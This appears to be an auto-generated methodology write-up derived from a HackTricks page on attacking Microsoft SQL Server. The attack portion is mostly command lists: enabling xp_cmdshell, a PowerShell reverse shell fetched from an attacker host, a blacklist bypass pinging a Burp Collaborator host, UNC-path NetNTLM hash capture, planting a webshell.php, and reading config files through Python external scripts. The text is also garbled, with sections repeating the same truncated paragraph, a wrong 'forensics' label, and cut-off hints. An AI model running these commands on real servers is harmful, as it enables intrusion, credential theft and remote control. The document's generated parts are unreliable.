# 1433 - Pentesting MSSQL - Microsoft SQL Server

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-11F3C1C9F4E063AF`
> Repository: shishirsub10/hacktricks
> Original path: network-services-pentesting/pentesting-mssql-microsoft-sql-server/README.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-mssql-microsoft-sql-server/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `registry_analysis`
**Platform:** Unknown
**Difficulty:** 

## Description

1. Securable: Defined as the resources managed by SQL Server for access control. These are categorized into: Server – Examples include databases, logins, endpoints, availability groups, and server roles. Database – Examples cover database role, application roles, schema, certificates, full text catalogs, and users. Schema – Includes tables, views, procedures, functions, synonyms, etc. 2. Permission: Associated with SQL Server securables, permissions such as ALTER, CONTROL, and CREATE can be granted to a principal. Management of permissions occurs at two levels: Server Level using logins Database Level using users 3. Principal: This term refers to the entity that is granted permission to a se

## Concept

1. Securable: Defined as the resources managed by SQL Server for access control. These are categorized into: Server – Examples include databases, logins, endpoints, availability groups, and server roles. Database – Examples cover database role, application roles, schema, certificates, full text catalogs, and users. Schema – Includes tables, views, procedures, functions, synonyms, etc. 2. Permission: Associated with SQL Server securables, permissions such as ALTER, CONTROL, and CREATE can be granted to a principal. Management of permissions occurs at two levels: Server Level using logins Database Level using users 3. Principal: This term refers to the entity that is granted permission to a se

## Objective

1. Securable: Defined as the resources managed by SQL Server for access control. These are categorized into: Server – Examples include databases, logins, endpoints, availability groups, and server roles. Database – Examples cover database role, application roles, schema, certificates, full text catalogs, and users. Schema – Includes tables, views, procedures, functions, synonyms, etc. 2. Permission: Associated with SQL Server securables, permissions such as ALTER, CONTROL, and CREATE can be granted to a principal. Management of permissions occurs at two levels: Server Level using logins Database Level using users 3. Principal: This term refers to the entity that is granted permission to a se

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Basic Information
- Automatic Enumeration
- Get User
- Get Permissions

## Tools

nmap, python, file, crackmapexec, impacket, responder

## Phases

### analysis: Basic Information

From wikipedia: Microsoft SQL Server is a relational database management system developed by Microsoft. As a database server, it is a software product with the primary function of storing and retrieving data as requested by other software applications—which may run either on the same computer or on another computer across a network (including the Internet).\\ Default port: 1433

**Expected:** 1433/tcp open  ms-sql-s      Microsoft SQL Server 2017 14.00.1000.00; RTM

### enumeration: Automatic Enumeration

If you don't know anything about the service: {% hint style="info" %} If you don't have credentials you can try to guess them. You can use nmap or metasploit. Be careful, you can block accounts if you fail login several times using an existing username. {% endhint %}

```bash
nmap --script ms-sql-info,ms-sql-empty-password,ms-sql-xp-cmdshell,ms-sql-config,ms-sql-ntlm-info,ms-sql-tables,ms-sql-hasdbaccess,ms-sql-dac,ms-sql-dump-hashes --script-args mssql.instance-port=1433,mssql.username=sa,mssql.password=,mssql.instance-name=MSSQLSERVER -sV -p 1433 
msf> use auxiliary/scanner/mssql/mssql_ping
```

**Fallback:** if you fail login several times using an existing username.

### analysis: Get User

{% content-ref url="types-of-mssql-users.md" %} types-of-mssql-users.md {% endcontent-ref %}

Documented artifact:
# Get all the users and roles
select * from sys.database_principals;
## This query filters a bit the results
select name,
       create_date,
       modify_date,
       type_desc as type,
       authentication_type_desc as authentication_type,
       sid
from sys.database_principals
where type not in ('A', 'R')
order by name;

## Both of these select all the users of the current database (not the server).
## Interesting when you cannot acces the table sys.database_principals
EXEC sp_helpuser
SELECT * FROM sysusers

### analysis: Get Permissions

1. Securable: Defined as the resources managed by SQL Server for access control. These are categorized into: Server – Examples include databases, logins, endpoints, availability groups, and server roles. Database – Examples cover database role, application roles, schema, certificates, full text catalogs, and users. Schema – Includes tables, views, procedures, functions, synonyms, etc. 2. Permission: Associated with SQL Server securables, permissions such as ALTER, CONTROL, and CREATE can be gran

Documented artifact:
# Show all different securables names
SELECT distinct class_desc FROM sys.fn_builtin_permissions(DEFAULT);
# Show all possible permissions in MSSQL
SELECT * FROM sys.fn_builtin_permissions(DEFAULT);
# Get all my permissions over securable type SERVER
SELECT * FROM fn_my_permissions(NULL, 'SERVER');
# Get all my permissions over a database
USE 
SELECT * FROM fn_my_permissions(NULL, 'DATABASE');
# Get members of the role "sysadmin"
Use master
EXEC sp_helpsrvrolemember 'sysadmin';
# Get if the current user is sysadmin
SELECT IS_SRVROLEMEMBER('sysadmin');
# Get users that can run xp_cmdshell
Use master
EXEC sp_helprotect 'xp_cmdshell'

### analysis: Execute OS Commands

{% hint style="danger" %} Note that in order to be able to execute commands it's not only necessary to have xp_cmdshell enabled, but also have the EXECUTE permission on the xp_cmdshell stored procedure. You can get who (except sysadmins) can use xp_cmdshell with:

Documented artifact:
Use master
EXEC sp_helprotect 'xp_cmdshell'

### analysis: Execute OS Commands (command 2)

{% hint style="danger" %} Note that in order to be able to execute commands it's not only necessary to have xp_cmdshell enabled, but also have the EXECUTE permission on the xp_cmdshell stored procedure. You can get who (except sysadmins) can use xp_cmdshell with:

```bash
# Username + Password + CMD command
crackmapexec mssql -d  -u  -p  -x "whoami"
# Username + Hash + PS command
crackmapexec mssql -d  -u  -H  -X '$PSVersionTable'

# Check if xp_cmdshell is enabled
SELECT * FROM sys.configurations WHERE name = 'xp_cmdshell';

# This turns on advanced options and is needed to configure xp_cmdshell
sp_configure 'show advanced options', '1'
RECONFIGURE
#This enables xp_cmdshell
sp_configure 'xp_cmdshell', '1'
RECONFIGURE

#One liner
EXEC sp_configure 'Show Advanced Options', 1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;

# Quickly check what the service account is via xp_cmdshell
EXEC master..xp_cmdshell 'whoami'
# Get Rev shell
EXEC xp_cmdshell 'echo IEX(New-Object Net.WebClient).DownloadString("http://{target_ip}:8000/rev.ps1") | powershell -noprofile'

# Bypass blackisted "EXEC xp_cmdshell"
'; DECLARE @x AS VARCHAR(100)='xp_cmdshell'; EXEC @x 'ping k7s3rpqn8ti91kvy0h44pre35ublza.burpcollaborator.net' —
```

### exploitation: Steal NetNTLM hash / Relay attack

You should start a SMB server to capture the hash used in the authentication (impacket-smbserver or responder for example). {% hint style="warning" %} You can check if who (apart sysadmins) has permissions to run those MSSQL functions with: Using tools such as responder or Inveigh it's possible to steal the NetNTLM hash.\ You can see how to use these tools in: {% content-ref url="../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attack

```bash
xp_dirtree '\\\any\thing'
exec master.dbo.xp_dirtree '\\\any\thing'
EXEC master..xp_subdirs '\\\anything\'
EXEC master..xp_fileexist '\\\anything\'

# Capture hash
sudo responder -I tun0
sudo impacket-smbserver share ./ -smb2support
msf> use auxiliary/admin/mssql/mssql_ntlm_stealer
```

### exploitation: Steal NetNTLM hash / Relay attack (command 2)

You should start a SMB server to capture the hash used in the authentication (impacket-smbserver or responder for example). {% hint style="warning" %} You can check if who (apart sysadmins) has permissions to run those MSSQL functions with: Using tools such as responder or Inveigh it's possible to steal the NetNTLM hash.\ You can see how to use these tools in: {% content-ref url="../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attack

Documented artifact:
Use master;
EXEC sp_helprotect 'xp_dirtree';
EXEC sp_helprotect 'xp_subdirs';
EXEC sp_helprotect 'xp_fileexist';

### analysis: **Write Files**

To write files using MSSQL, we need to enable Ole Automation Procedures, which requires admin privileges, and then execute some stored procedures to create the file:

```bash
# Enable Ole Automation Procedures
sp_configure 'show advanced options', 1
RECONFIGURE

sp_configure 'Ole Automation Procedures', 1
RECONFIGURE

# Create a File
DECLARE @OLE INT
DECLARE @FileID INT
EXECUTE sp_OACreate 'Scripting.FileSystemObject', @OLE OUT
EXECUTE sp_OAMethod @OLE, 'OpenTextFile', @FileID OUT, 'c:\inetpub\wwwroot\webshell.php', 8, 1
EXECUTE sp_OAMethod @FileID, 'WriteLine', Null, ''
EXECUTE sp_OADestroy @FileID
EXECUTE sp_OADestroy @OLE
```

### analysis: **Read file with** OPENROWSET

By default, MSSQL allows file read on any file in the operating system to which the account has read access. We can use the following SQL query: However, the BULK option requires the ADMINISTER BULK OPERATIONS or the ADMINISTER DATABASE BULK OPERATIONS permission.

Documented artifact:
SELECT * FROM OPENROWSET(BULK N'C:/Windows/System32/drivers/etc/hosts', SINGLE_CLOB) AS Contents

### analysis: **Read file with** OPENROWSET (command 2)

By default, MSSQL allows file read on any file in the operating system to which the account has read access. We can use the following SQL query: However, the BULK option requires the ADMINISTER BULK OPERATIONS or the ADMINISTER DATABASE BULK OPERATIONS permission.

Documented artifact:
# Check if you have it
SELECT * FROM fn_my_permissions(NULL, 'SERVER') WHERE permission_name='ADMINISTER BULK OPERATIONS' OR permission_name='ADMINISTER DATABASE BULK OPERATIONS';

### exploitation: **RCE/Read files executing scripts (Python and R)**

MSSQL could allow you to execute scripts in Python and/or R. These code will be executed by a different user than the one using xp\_cmdshell to execute commands. Example trying to execute a 'R' _"Hellow World!"_ not working: Example using configured python to perform several actions:

Documented artifact:
# Print the user being used (and execute commands)
EXECUTE sp_execute_external_script @language = N'Python', @script = N'print(__import__("getpass").getuser())'
EXECUTE sp_execute_external_script @language = N'Python', @script = N'print(__import__("os").system("whoami"))'
#Open and read a file
EXECUTE sp_execute_external_script @language = N'Python', @script = N'print(open("C:\\inetpub\\wwwroot\\web.config", "r").read())'
#Multiline
EXECUTE sp_execute_external_script @language = N'Python', @script = N'
import sys
print(sys.version)
'
GO

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `network-services-pentesting/pentesting-mssql-microsoft-sql-server/README.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-mssql-microsoft-sql-server/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
